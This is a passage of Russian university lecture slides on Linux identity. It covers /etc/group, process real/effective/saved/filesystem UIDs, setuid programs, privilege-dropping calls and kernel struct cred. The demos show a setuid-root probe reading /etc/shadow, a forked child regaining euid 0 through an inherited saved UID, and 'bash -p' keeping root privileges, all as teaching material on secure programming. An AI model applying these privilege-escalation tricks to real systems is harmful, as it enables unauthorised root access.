Привилегии определяются числовым UID, а не именем. Вывод: запись в /etc/passwd эквивалентна root-доступу –
поэтому обычным пользователям файл доступен только на чтение. Полный сценарий –
demos/01-passwd-uid-zero.sh.
-->

---
layout: section
---

# 2. Идентификация

<SectionTOC prefix="2" :current="3" :items="[
  'Субъекты и объекты',
  'Файл паролей <code>/etc/passwd</code>',
  'Файл групп <code>/etc/group</code>',
  'Идентификаторы процесса',
  'Реализация в ядре Linux',
]" />

---

# `/etc/group`: назначение и формат

<div>

**`/etc/group`** – локальная **база групп**: определяет группы системы – по ней система
сопоставляет имя группы с GID и узнаёт **состав** группы, то есть вторичное членство
пользователей (<Man p="group(5)" />). Вместе с `/etc/passwd` файл полностью задаёт
принадлежность пользователя к группам (раздел 2.1).

Формат: текстовый файл; **одна строка – одна группа**; строка – **4 поля**,
разделённых двоеточием `:`. Поле не может содержать `:`; пустое поле – значение не задано.

</div>

<FieldRecord class="mt-3" size="1rem" legendSize="0.78rem" :cols="2"
  :fields="['project', { t: 'x', hot: true }, '1010', 'bob,alice']"
  :legend="[
    'имя группы (group name)',
    { t: 'признак наличия пароля группы', hot: true },
    'GID – идентификатор группы',
    'члены группы – те, для кого она вторичная, – через запятую',
  ]"
/>

<div class="grid grid-cols-[1fr_1.15fr] gap-4 mt-3 items-start">
<div>

<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Поле 2 – признак наличия пароля группы</b>
<div class="mt-1 space-y-1">
<div><code>x</code> – хеш пароля группы хранится в <code>/etc/gshadow</code> (раздел 3)</div>
<div><i>пусто</i> – пароль группы не задан (<Man p="group(5)" />)</div>
</div>
</div>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
Первичная группа пользователя задаётся <b>не здесь</b>, а 4-м полем <code>/etc/passwd</code>;
имя пользователя не обязано присутствовать в списке членов своей первичной группы –
в примере список личной группы <code>bob</code> пуст.
</div>

</div>
<div>

<TerminalCapture src="captures/15-identification-basics.txt" section="2" lines="7-12" title="Ubuntu Server 26.04 · строки /etc/group" />

</div>
</div>

<Refs ids="man-group" />

<!--
Определение: /etc/group – локальная база групп: определяет группы системы, сопоставляет
имя группы с GID и перечисляет членов, то есть вторичное членство пользователей; вместе
с /etc/passwd файл полностью задаёт принадлежность пользователя к группам. Формат –
как у passwd: одна строка – одна группа, четыре поля через двоеточие. Поле 2 – признак
наличия пароля группы: x – хеш в /etc/gshadow (раздел 3), пусто – пароль не задан;
на практике пароли групп применяются редко. Поле 4 – члены группы через запятую: для
них группа вторичная. Первичная группа задаётся не здесь, а GID-полем /etc/passwd,
поэтому список личной группы bob пуст.
-->

---

# Демо 02: первичная и вторичные группы

<div class="grid grid-cols-[1.4fr_1fr] gap-4 mt-3 items-start">
<div>

<TerminalCapture src="captures/02-group-membership.txt" section="1" title="demo 02 · членство bob в двух базах" fontSize="0.54rem">
  <TCallout :line="2" :col="29" :span="57" :n="1" />
  <TCallout :line="5" :col="9" :span="23" :n="2" />
  <TCallout :line="8" :col="1" :span="11" :n="3" />
  <TCallout :line="11" :col="12" :span="4" :n="4" />
</TerminalCapture>

</div>
<div>

<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1.5">
<div><span class="co-ball">1</span> <code>groups=…</code> – все группы <code>bob</code>: первичная <code>bob</code> и вторичные <code>adm</code>, <code>sudo</code>, <code>users</code>, <code>project</code></div>
<div><span class="co-ball">2</span> вторичное членство записано в 4-м поле строк <code>/etc/group</code></div>
<div><span class="co-ball">3</span> личная группа <code>bob</code>: список членов пуст – первичное членство здесь не хранится</div>
<div><span class="co-ball">4</span> первичная группа – GID из 4-го поля <code>/etc/passwd</code></div>
</div>
</div>

<v-click>

<InfoCard icon="warning" fill="amber" head="Группа sudo" class="mt-2 text-xs">

членство в группе `sudo` (GID 27) даёт право выполнять команды от имени root –
состав этой группы нужно контролировать.

</InfoCard>

</v-click>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>Вывод:</b> членство в группах описано двумя файлами: первичная группа – GID
в <code>/etc/passwd</code>, вторичные – списки в <code>/etc/group</code>. <code>id bob</code>
читает базу; уже открытый сеанс изменения состава групп не увидит – нужен новый вход.
</div>

</v-click>

<SrcRef>
См. <code>demos/02-group-membership.sh</code>.
</SrcRef>

<!--
Демо: членство bob записано в двух базах. id bob: gid – первичная группа, groups –
полный список. В /etc/group bob перечислен в 4-м поле строк adm, sudo, users – это его
вторичные группы; список личной группы bob пуст, потому что первичное членство в
/etc/group не записывается – его задаёт GID в /etc/passwd. Перед записью bob добавлен в группы
adm, sudo и users (usermod -aG); в project он состоит с начала лекции. Попутно: членство в sudo (GID 27) даёт
право выполнять команды от имени root – состав группы нужно контролировать. Изменения
состава групп действуют после нового входа. Полный сценарий –
demos/02-group-membership.sh.
-->

---
layout: section
---

# 2. Идентификация

<SectionTOC prefix="2" :current="4" :items="[
  'Субъекты и объекты',
  'Файл паролей <code>/etc/passwd</code>',
  'Файл групп <code>/etc/group</code>',
  'Идентификаторы процесса',
  'Реализация в ядре Linux',
]" />

---

# Четыре идентификатора процесса определяют его привилегии

<div>

Субъект для монитора обращений – **процесс** (раздел 2.1). Процесс идентифицируется с помощью
UID пользователя, GID его первичной и дополнительных групп. Причём для каждого процесса
в учётных данных (credentials, <Man p="credentials(7)" />) определены по четыре вида UID и GID:

</div>

<div class="t-table text-xs mt-2">

| Идентификатор | Название | Назначение |
|---|---|---|
| **ruid** / rgid | real – реальный | кто запустил процесс: наследуется от родителя и хранит «настоящего» пользователя |
| **euid** / egid | effective – эффективный | по нему ядро проверяет привилегии процесса; euid 0 – права root |
| **suid** / sgid | saved – сохранённый | копия euid на момент запуска программы: позволяет временно сбросить привилегии и затем вернуть их |
| **fsuid** / fsgid | filesystem – файловый | по нему ядро проверяет доступ к файлам; следует за euid, развести их может лишь <Man p="setfsuid(2)" /> |

</div>

<div class="mt-2 p-2 border-l-4 border-sky-500 bg-sky-500/10 text-xs">
В <code>/proc/PID/status</code> строки <code>Uid:</code> и <code>Gid:</code> содержат четыре
колонки <b>именно в этом порядке</b>: real, effective, saved, filesystem (<Man p="proc(5)" />).
Строка <code>Groups:</code> – вторичные группы процесса (раздел 2.3).
</div>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
У обычного процесса все четыре значения совпадают. Расходятся они после запуска
<b>setuid/setgid-программы</b> (например, <code>passwd</code>) или системных вызовов
изменения идентификаторов – далее в этом разделе.
</div>

<Refs ids="man-credentials man-proc kerrisk-tlpi" />

<!--
Терминология: у процесса не один UID, а четыре (и столько же GID) – часть его учётных
данных. Решения о правах ядро принимает по effective (для файлов – по filesystem, который
следует за effective). Real хранит, кто запустил. Saved – копия euid на момент
запуска программы: нужен, чтобы программа могла временно понизить привилегии и вернуть их
(демо 04). Порядок колонок Uid:/Gid: в /proc/PID/status – real, effective, saved,
filesystem; это ответ на вопрос со слайда «Субъекты и объекты» (раздел 2.1).
-->

---

# Демо 03: идентификаторы процесса в `/proc`

<div class="grid grid-cols-[1fr_1.3fr] gap-4 mt-3 items-start">
<div>

<TerminalCapture src="captures/03-process-credentials.txt" section="1" title="demo 03 · оболочка root">
  <TCallout :line="3" :col="9" :span="25" :n="1" />
</TerminalCapture>

</div>
<div>

<TerminalCapture src="captures/03-process-credentials.txt" section="2" title="demo 03 · процесс пользователя bob">
  <TCallout :line="5" :col="9" :span="28" :n="2" />
  <TCallout :line="10" :col="10" :span="22" :n="3" />
</TerminalCapture>

</div>
</div>

<div class="mt-2 p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1.5">
<div><span class="co-ball">1</span> у оболочки root все четыре идентификатора – 0; порядок колонок: real, effective, saved, filesystem</div>
<div><span class="co-ball">2</span> фоновый <code>sleep</code> пользователя <code>bob</code>: четыре значения 1001 – у обычного процесса они совпадают</div>
<div><span class="co-ball">3</span> те же идентификаторы по отдельности показывает <code>ps</code> (столбцы <code>RUID</code>…<code>FSUID</code>, <code>RGID</code>…<code>FSGID</code>)</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>Вывод:</b> пока процесс не запускал setuid-программ и не менял идентификаторы сам,
все четыре значения равны UID вошедшего пользователя и просто наследуются.
Когда они расходятся – следующий слайд.
</div>

</v-click>

<SrcRef>
См. <code>demos/03-process-credentials.sh</code>.
</SrcRef>

<!--
Сначала root-оболочка: grep по /proc/$$/status – четыре нуля в Uid и Gid. Затем фоновый
sleep пользователя bob: четыре 1001. Пока все значения совпадают; те же числа по
отдельности выводит ps (ruid,euid,suid,fsuid). Способы, которыми значения могут
разойтись, – следующий слайд.
-->

---

# euid расходится с ruid в двух сценариях

<div>

В демонстрации все четыре идентификатора совпадали. Ядро изменяет euid независимо
от ruid только в двух точках – других способов «разойтись» у идентификаторов нет:

</div>

<div class="t-table text-xs mt-2">

| Механизм | Момент срабатывания | Кто управляет |
|---|---|---|
| **setuid/setgid-бит** на исполняемом файле | запуск программы: при <Man p="execve(2)" /> ядро делает euid/egid равными UID владельца и GID группы файла | владелец файла или root заранее помечает файл: `chmod u+s`, `chmod g+s` |
| **системные вызовы** <Man p="setuid(2)" />, <Man p="seteuid(2)" />, <Man p="setresuid(2)" /> и их GID-аналоги | в любой момент работы: процесс меняет собственные идентификаторы | ядро: привилегированному процессу – любые значения, остальным – лишь перестановка своих (следующий слайд) |

</div>

<div class="mt-2 p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Типовые сценарии, требующие euid&nbsp;≠&nbsp;ruid:</b>
<div class="mt-1 space-y-1">
<div>– <b>доступ пользователя к защищённому объекту</b>: <Man p="passwd(1)" /> с euid 0 пишет в <code>/etc/shadow</code>, а по ruid определяет, чей пароль менять (демо далее);</div>
<div>– <b>выполнение команд от имени другого пользователя</b>: setuid-root-программы <code>su</code> и <code>sudo</code>;</div>
<div>– <b>доступ через группу файла</b>: setgid-программа <Man p="chage(1)" /> читает <code>/etc/shadow</code> с egid группы <code>shadow</code>, не включая в неё пользователей (раздел 3);</div>
<div>– <b>временное понижение привилегий</b>: привилегированный процесс опускает euid до ruid на время опасных операций и затем возвращает – слайд «Безопасное программирование».</div>
</div>
</div>

<Refs ids="man-credentials man-execve man-setuid kerrisk-tlpi" />

<!--
До сих пор идентификаторы совпадали. Разойтись euid и ruid могут ровно двумя путями:
setuid/setgid-бит на исполняемом файле (срабатывает внутри execve: euid становится
равным владельцу файла) и системные вызовы семейства set*uid – их правила на следующем
слайде. fork не в счёт: он лишь копирует потомку уже разошедшийся набор родителя.
Сценарии: passwd (euid даёт запись в shadow, ruid говорит, чей пароль менять), su и
sudo (смена пользователя), setgid-программы для доступа через группу файла (chage
и expiry в Ubuntu 26.04 – setgid shadow; wall с 24.04 setgid-бита лишён,
CVE-2024-28085), временное понижение привилегий
привилегированной программой – развитие в слайде о безопасном программировании.
Демонстрация расхождения на примере passwd – после него.
-->

---

# Системные вызовы изменения идентификаторов

<div>

Процесс не может произвольно «стать» другим пользователем: идентификаторы хранит ядро,
а менять их позволяют лишь системные вызовы со строгими правилами (<Man p="credentials(7)" />).

</div>

<div class="t-table text-xs mt-2">

| Вызов | Привилегированный процесс (euid 0) | Непривилегированный процесс |
|---|---|---|
| <Man p="setuid(2)" />&nbsp;`(u)` | устанавливает **все три** (ruid, euid, suid) в `u` – переход необратим | устанавливает **только euid**; `u` обязан совпадать с ruid или suid |
| <Man p="seteuid(2)" />&nbsp;`(u)` | устанавливает euid в любое значение | устанавливает euid; `u` – только своё ruid или suid: «переключение» между уже имеющимися значениями |
| <Man p="setresuid(2)" />&nbsp;`(r,e,s)` | задаёт все три независимо; `-1` – «не менять» | каждое новое значение – одно из текущих ruid/euid/suid; `-1` – «не менять» |

</div>

<div class="text-xs opacity-70 mt-1">
У каждого вызова есть GID-аналог: <Man p="setgid(2)" />, <Man p="setegid(2)" />,
<Man p="setresgid(2)" />. «Привилегированный» – строго: имеющий capability
<code>CAP_SETUID</code> (<Man p="capabilities(7)" />); классически это euid 0.
</div>

<div class="mt-3 p-3 border-l-4 border-amber-500 bg-amber-500/10">
<b>Ключевое правило:</b> непривилегированный процесс не может получить <b>чужой</b>
идентификатор – только переставлять <b>свои</b> ruid/euid/suid. Новые UID появляются
у процесса лишь двумя путями: вход в систему и запуск setuid-программ.
</div>

<Refs ids="man-setuid man-seteuid man-setresuid man-credentials" />

<!--
Менять идентификаторы можно только через системные вызовы, и для непривилегированного
процесса выбор строго ограничен: любой из вызовов разрешает лишь значения из его
собственного набора ruid/euid/suid. setuid у привилегированного процесса – необратимый
переход (затирает все три), у непривилегированного – меняет только euid. seteuid меняет
только euid. setresuid задаёт все три явно и поэтому рекомендуется для надёжного сброса.
Следствие: получить чужой UID процесс может только через логин или setuid-программу.
-->

---

# `fork(2)` и `execve(2)`: правила наследования

<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Назначение saved UID:</b> setuid-программа понижает привилегии на время опасных операций –
<code>seteuid(ruid)</code> – и затем возвращает их: <code>seteuid(suid)</code>.
Непривилегированному процессу ядро разрешает установить euid только в ruid или suid
(предыдущий слайд) – без сохранённой копии вернуть привилегии было бы невозможно.
</div>

<div class="grid grid-cols-[1fr_1.35fr] gap-4 mt-3 items-start">
<div>

**Алгоритм ядра** (Керриск, гл. 9; <Man p="execve(2)" />):

```text
при fork():
    потомок получает точные копии
    всех идентификаторов родителя

при execve(P):
    если setuid-бит(P):
        euid ← UID владельца P
    если setgid-бит(P):
        egid ← GID группы P
    suid ← euid    # всегда
    sgid ← egid    # всегда
    ruid, rgid не меняются
```

</div>
<div>

<div class="t-table text-xs">

| Действие | ruid | euid | suid |
|---|---|---|---|
| `fork(2)`: создание потомка | наследуется копия | наследуется копия | наследуется копия |
| `execve(2)`: обычная программа | сохраняется | сохраняется | перезаписывается копией euid |
| `execve(2)`: setuid-программа | сохраняется | становится равным UID владельца файла | перезаписывается копией нового euid |

</div>

<div class="mt-2 p-2 border-l-4 border-red-500 bg-red-500/10 text-xs">
<b>Подвох:</b> suid перезаписывается при <b>каждом</b> <code>execve</code>. Программа
с временно пониженным euid, запустив другую программу, теряет сохранённые привилегии
насовсем – а с непониженным передаст euid 0 дальше (демо 04).
</div>

</div>
</div>

<Refs ids="man-execve man-credentials kerrisk-tlpi" />

<!--
Два механизма передачи идентификаторов. fork копирует всё. execve: у обычных файлов
euid сохраняется, у setuid-файлов становится равным владельцу; saved UID при каждом
execve перезаписывается копией (нового) euid – в этом и ловушка: временно пониженные
привилегии execve фиксирует навсегда, а непониженные – передаёт запускаемой программе.
Алгоритм – по Керриску (TLPI, гл. 9) и execve(2). «Качели привилегий» seteuid(ruid)/seteuid(suid)
работают благодаря сохранённому UID: непривилегированному euid разрешён только из
множества {ruid, suid}.
-->

---

# Концепция безопасного программирования

<div>

setuid-программы – классический источник уязвимостей: любая ошибка в них исполняется
с правами root. Правила обращения с привилегиями (Керриск, гл. 38):

</div>

<div class="grid grid-cols-[1.1fr_1fr] gap-4 -mt-5 items-start">
<div>

**Держать привилегии минимум времени** – «качели привилегий»:

```c
uid_t euid = geteuid();  /* владелец исполняемого файла */
/* привилегированные операции */

seteuid(getuid());       /* сброс: права пользователя */
/* …разбор ввода, вычисления, файлы… */

seteuid(euid);           /* возврат: права владельца */
/* привилегированные операции */

setuid(getuid());       /* окончательный сброс прав */
```

<div class="mt-1 p-2 border-l-4 border-sky-500 bg-sky-500/10 text-xs">
Привилегии больше не нужны – <b>сбрасывать насовсем</b>: <code>setuid(getuid())</code>
при euid 0 затирает все три идентификатора; надёжнее явный
<code>setresuid(u,&nbsp;u,&nbsp;u)</code>.
</div>

</div>
<div class="text-xs">

**Типичные ошибки:**

- **не проверен код возврата** вызова `set*uid` – незамеченный отказ сброса привилегий
  оборачивался уязвимостями (sendmail); проверять результат и `getresuid(2)`;
- **временный сброс считают окончательным**: suid наследуется при `fork(2)`
  и перезаписывается только `execve`/`setuid` – потомок вернёт euid 0 (демо 04);
- **оболочка из привилегированного процесса**: `system()`, `popen()` с euid 0 –
  запуск интерпретатора с правами root.

**Лучше вообще без setuid root:** отдельный псевдопользователь службы
(раздел 2.2), файловые capabilities (<Man p="capabilities(7)" />), `sudo`.

</div>
</div>

<Refs ids="kerrisk-tlpi man-setuid man-capabilities" />

<!--
Концепция безопасного программирования с привилегиями – по Керриску (TLPI, гл. 38
Writing Secure Privileged Programs) и Saltzer–Schroeder (принцип наименьших привилегий).
«Качели привилегий»: сбросить euid сразу после старта, возвращать только вокруг привилегированной
операции. Насовсем – setuid(getuid()) или явный setresuid(u,u,u); обязательно проверять
код возврата: у sendmail неудавшийся setuid (у процесса была отнята capability CAP_SETUID) однажды остался незамеченным.
Помнить о наследовании: suid переживает fork – «пониженные» воркеры могут вернуть root.
Современная альтернатива setuid-root – служебные учётные записи, file capabilities, sudo.
-->

---

# Демо 03: setuid-программа работает с чужим euid

<div class="grid grid-cols-[1.3fr_1fr] gap-4 mt-3 items-start">
<div>

<TerminalCapture src="captures/03-process-credentials.txt" section="3" title="demo 03 · passwd, запущенный bob">
  <TCallout :line="2" :col="4" :span="1" :n="1" />
  <TCallout :line="2" :col="14" :span="4" :n="2" />
  <TCallout :line="8" :col="9" :span="4" :n="3" />
  <TCallout :line="8" :col="17" :span="17" :n="4" />
</TerminalCapture>

</div>
<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1.5">
<div><span class="co-ball">1</span> у <code>/usr/bin/passwd</code> вместо <code>x</code> – бит <code>s</code> (setuid): «при запуске дать процессу euid владельца файла»</div>
<div><span class="co-ball">2</span> владелец файла – <code>root</code></div>
<div><span class="co-ball">3</span> ruid не изменился: 1001 – по нему <code>passwd</code> знает, чей пароль менять</div>
<div><span class="co-ball">4</span> euid, suid и fsuid стали 0 – процесс действует с правами root; внизу то же показывает <code>ps</code></div>
</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>Вывод:</b> setuid-программа работает с правами <b>владельца файла</b>, но по ruid «помнит»
реального пользователя – так <Man p="passwd(1)" /> пишет в недоступный остальным
<code>/etc/shadow</code> (раздел 3). Значения – в точности по алгоритму
<Man p="execve(2)" />: euid стал равен владельцу файла, suid – копии нового euid.
</div>

</v-click>

<SrcRef>
См. <code>demos/03-process-credentials.sh</code>.
</SrcRef>

<!--
Ответ на вопрос «зачем процессу отдельные real и effective»: passwd должен записывать
в недоступный пользователю /etc/shadow, поэтому файл /usr/bin/passwd имеет setuid-бит:
при execve euid (и вслед за ним suid и fsuid) становится равным владельцу файла – root.
ruid остаётся прежним: по нему passwd знает, чей пароль менять. Демонстрация
подтверждает алгоритм execve с предыдущих слайдов.
-->

---

# Демо 04: `fork` наследует все идентификаторы

<div class="grid grid-cols-[1.35fr_1fr] gap-4 mt-3 items-start">
<div>

<TerminalCapture src="captures/04-uid-inheritance.txt" section="1" title="demo 04 · подготовка: setuid-утилита idprobe" fontSize="0.5rem" />

<div class="mt-2" />

<TerminalCapture src="captures/04-uid-inheritance.txt" section="2" title="demo 04 · idprobe fork (печатает getresuid)">
  <TCallout :line="2" :col="43" :span="13" :n="1" />
  <TCallout :line="3" :col="43" :span="16" :n="2" />
  <TCallout :line="4" :col="33" :span="26" :n="3" />
  <TCallout :line="5" :col="43" :span="6" :n="4" />
</TerminalCapture>

</div>
<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1.5">
<div><span class="co-ball">1</span> setuid-бит на <code>idprobe</code> дал euid = suid = 0; ruid остался 1001</div>
<div><span class="co-ball">2</span> родитель временно сбросил привилегии: <code>seteuid(ruid)</code> изменил только euid – suid всё ещё 0</div>
<div><span class="co-ball">3</span> потомок после <code>fork</code> – точные копии всех трёх идентификаторов, включая suid = 0</div>
<div><span class="co-ball">4</span> потомку достаточно <code>seteuid(0)</code>, чтобы вернуть права root (родителю – тоже)</div>
</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>Вывод:</b> «сброшенные» через <code>seteuid</code> привилегии не исчезают при
<code>fork</code>: потомок наследует suid = 0 и может вернуть root. Программа, понизившая
euid и запускающая воркеры, не делает их непривилегированными.
</div>

</v-click>

<SrcRef>
См. <code>demos/04-uid-inheritance.sh</code> – компилирует <code>idprobe</code> и прогоняет
крайние случаи наследования.
</SrcRef>

<!--
Сверху подготовка: сборка idprobe (печатает getresuid), setuid-бит, владелец root.
Запуск bob: setuid-бит дал euid=suid=0. Родитель понизил привилегии (seteuid(ruid))
до fork – потомок унаследовал пониженный euid, но и suid=0 тоже: обоим достаточно
seteuid(0), чтобы вернуть права. Классическая ошибка: программа «сбросила привилегии»
через seteuid и форкает воркеров, считая их непривилегированными.
-->

---

# Демо 04: сброс привилегий – `seteuid` против `setuid`

<div class="grid grid-cols-[1.35fr_1fr] gap-4 mt-3 items-start">
<div>

<TerminalCapture src="captures/04-uid-inheritance.txt" section="3" title="demo 04 · idprobe drop: пробует открыть /etc/shadow">
  <TCallout :line="4" :col="43" :span="16" :n="1" />
  <TCallout :line="5" :col="22" :span="17" :n="2" />
  <TCallout :line="6" :col="43" :span="6" :n="3" />
  <TCallout :line="8" :col="43" :span="19" :n="4" />
  <TCallout :line="9" :col="12" :span="23" :n="5" />
</TerminalCapture>

</div>
<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1.5">
<div><span class="co-ball">1</span> временный сброс: <code>seteuid(ruid)</code> изменил только euid; suid хранит 0</div>
<div><span class="co-ball">2</span> проверка делом: открыть <code>/etc/shadow</code> уже нельзя</div>
<div><span class="co-ball">3</span> возврат: <code>seteuid(suid)</code> – euid снова 0, файл открывается</div>
<div><span class="co-ball">4</span> окончательный сброс: <code>setuid(ruid)</code> при euid 0 затёр <b>все три</b> – suid тоже стал 1001</div>
<div><span class="co-ball">5</span> вернуть root нельзя: <code>setuid(0)</code> → <code>Operation not permitted</code></div>
</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>Вывод:</b> <code>seteuid</code> меняет только euid – сброс обратим, пока suid хранит 0;
<code>setuid</code> у привилегированного процесса заменяет все три идентификатора – так
привилегии сбрасывают «насовсем» (предыдущий слайд).
</div>

</v-click>

<SrcRef>
См. <code>demos/04-uid-inheritance.sh</code>.
</SrcRef>

<!--
«Качели привилегий» в действии, с функциональной проверкой – попыткой открыть /etc/shadow
(0640 root:shadow). seteuid(ruid): euid=1001, файл недоступен, но suid хранит 0 –
seteuid(suid) возвращает euid=0, файл снова открывается. setuid(ruid) при euid=0 –
привилегированный вариант вызова: затирает все три идентификатора; setuid(0) после
этого – EPERM, привилегии потеряны окончательно. Эксперимент повторяет exp_3/exp_4
из учебного примера 03_resids_output_ids.c (.sources/misc).
-->

---

# Демо 04: `execve` и оболочки

<div class="grid grid-cols-[1.35fr_1fr] gap-4 mt-3 items-start">
<div>

<TerminalCapture src="captures/04-uid-inheritance.txt" section="4" title="demo 04 · execve без setuid-бита: запуск id">
  <TCallout :line="3" :col="29" :span="12" :n="1" />
</TerminalCapture>

<div class="mt-2" />

<TerminalCapture src="captures/04-uid-inheritance.txt" section="5" title="demo 04 · крайний случай: bash" padBottom="0.4em">
  <TCallout :line="3" :col="29" :span="30" :n="2" />
  <TCallout :line="7" :col="29" :span="12" :n="3" />
</TerminalCapture>

</div>
<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1.5">
<div><span class="co-ball">1</span> обычный <code>execve</code> (запуск <code>id</code>) идентификаторы не изменил: <code>euid=0(root)</code> на месте</div>
<div><span class="co-ball">2</span> а после запуска <code>bash</code> euid 0 исчез – оболочка <b>сама</b> выровняла euid по ruid</div>
<div><span class="co-ball">3</span> <code>bash -p</code> (privileged) эффективный UID сохраняет</div>
</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>Вывод:</b> ядро при <code>execve</code> без setuid-бита идентификаторы не трогает;
euid сбрасывает сам <code>bash</code> – защита от случайного запуска привилегированной
оболочки (<Man p="bash(1)" />). Многие «неожиданные» потери привилегий в setuid-обёртках
объясняются именно этим.
</div>

</v-click>

<SrcRef>
См. <code>demos/04-uid-inheritance.sh</code>.
</SrcRef>

<!--
Первый запуск: execve(id) – ядро ничего не сбрасывает, id честно показывает euid=0(root).
Второй: тот же трюк с bash не работает – при euid ≠ ruid bash сам выравнивает euid по
ruid; это политика оболочки, не ядра; флаг -p (privileged) её отключает – bash(1).
-->

---

# Демо 04: setuid-бит на скрипте игнорируется

<div class="grid grid-cols-[1.35fr_1fr] gap-4 mt-3 items-start">
<div>

<TerminalCapture src="captures/04-uid-inheritance.txt" section="6" title="demo 04 · крайний случай: скрипт с setuid-битом">
  <TCallout :line="2" :col="1" :span="11" :n="1" />
  <TCallout :line="6" :col="4" :span="1" :n="2" />
  <TCallout :line="9" :col="1" :span="58" :n="3" />
</TerminalCapture>

</div>
<div class="p-3 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Читаем демонстрацию:</b>
<div class="mt-1 space-y-1.5">
<div><span class="co-ball">1</span> файл – скрипт: первая строка <code>#!</code> (интерпретируемый файл)</div>
<div><span class="co-ball">2</span> setuid-бит установлен, владелец – root: всё как у <code>idprobe</code></div>
<div><span class="co-ball">3</span> но привилегий нет: в выводе <code>id</code> нет <code>euid=0</code> – бит не сработал</div>
</div>
</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>Вывод:</b> для <code>#!</code>-файлов ядро <b>игнорирует setuid/setgid-биты</b>:
исполняется не скрипт, а интерпретатор, и между открытием файла ядром и его чтением
интерпретатором возможна подмена – состояние гонки. Привилегированные обёртки делают
бинарными – или используют <code>sudo</code>.
</div>

</v-click>

<SrcRef>
См. <code>demos/04-uid-inheritance.sh</code>.
</SrcRef>

<!--
Исторически setuid-скрипты были источником уязвимостей (гонка между execve и открытием
скрипта интерпретатором), поэтому Linux просто игнорирует setuid/setgid-биты на файлах
с shebang: id внутри скрипта показывает обычные права, хотя бит установлен и владелец –
root.
-->

---
layout: section
---

# 2. Идентификация

<SectionTOC prefix="2" :current="5" :items="[
  'Субъекты и объекты',
  'Файл паролей <code>/etc/passwd</code>',
  'Файл групп <code>/etc/group</code>',
  'Идентификаторы процесса',
  'Реализация в ядре Linux',
]" />

---

# Исходный код ядра: `struct cred`

<div class="grid grid-cols-[1.25fr_1fr] gap-4">
<div>

<CodeSnippet src="snippets/cred-struct.h" title="include/linux/cred.h" tag="Linux v6.18">
  <TCallout :line="3" :col="9" :span="6" :rows="8" :n="1" />
  <TCallout :line="12" :col="9" :span="30" :n="2" />
</CodeSnippet>

- Все идентификаторы процесса живут в одной структуре **`struct cred`** – вместе с capabilities, keyrings и ссылкой на user namespace (строки 121–140 опущены).
- `task_struct` каждого процесса держит указатель на **неизменяемый** `cred`: смена идентификаторов – это подготовка новой копии (`prepare_creds`) и её атомарная фиксация (`commit_creds`).

</div>
<div>

<CodeSnippet src="snippets/uidgid_types.h" title="include/linux/uidgid_types.h" />

<CodeSnippet src="snippets/cred-group_info.h" title="include/linux/cred.h" />

<div class="text-xs mt-2">
<div><span class="co-ball">1</span> поля идентификаторов – не «сырые» числа, а обёртки <code>kuid_t</code>/<code>kgid_t</code> над <code>uid_t</code>/<code>gid_t</code>: система типов не даёт перепутать UID пространства ядра с UID из пользовательского пространства</div>
<div class="mt-1"><span class="co-ball">2</span> вторичные группы хранятся отдельной структурой <code>group_info</code> – счётчик ссылок и массив GID переменной длины</div>
</div>

</div>
</div>

<div class="text-xs opacity-70 mt-2">
Linux v6.18 (LTS):
<a href="https://github.com/torvalds/linux/blob/v6.18/include/linux/cred.h#L111">include/linux/cred.h#L111</a> ·
<a href="https://github.com/torvalds/linux/blob/v6.18/include/linux/uidgid_types.h#L7">uidgid_types.h#L7</a>.
</div>

<Refs ids="linux-kernel man-credentials" />

<!--
Раздел 2.5 «Реализация в ядре Linux»: смотрим, как то, что мы видели в /proc, определено в ядре.
Комментарии в struct cred дословно повторяют терминологию credentials(7): real/saved/effective/VFS;
именно эти поля показывают /proc/PID/status и ps (демо 03). kuid_t/kgid_t – приём
«типобезопасной обёртки»: внутри лишь uid_t val, но присвоить kuid_t «сырое» число без
явного преобразования (make_kuid/from_kuid) компилятор не позволит – защита от смешения
отображений user namespace.
-->

---

# Исходный код ядра: выбор эффективного UID

<div class="grid grid-cols-2 gap-4">
<div>

<CodeSnippet src="snippets/cred-current.h" title="include/linux/cred.h" tag="Linux v6.18">
  <TCallout :line="3" :col="9" :span="20" :n="1" />
</CodeSnippet>

</div>
<div>

<CodeSnippet src="snippets/sys-getuid.c" title="kernel/sys.c">
  <TCallout :line="10" :col="52" :span="14" :n="2" />
</CodeSnippet>

</div>
</div>

<div class="mt-3">

<span class="co-ball">1</span> Макросы <code>current_uid()</code>/<code>current_euid()</code> выбирают поле <code>uid</code>/<code>euid</code> из <code>cred</code> **текущего**
процесса – <span class="co-ball">2</span> так реализованы системные вызовы <Man p="getuid(2)" /> и <Man p="geteuid(2)" />.
Проверки доступа к файлам используют `current_fsuid()` (следующий слайд).

</div>

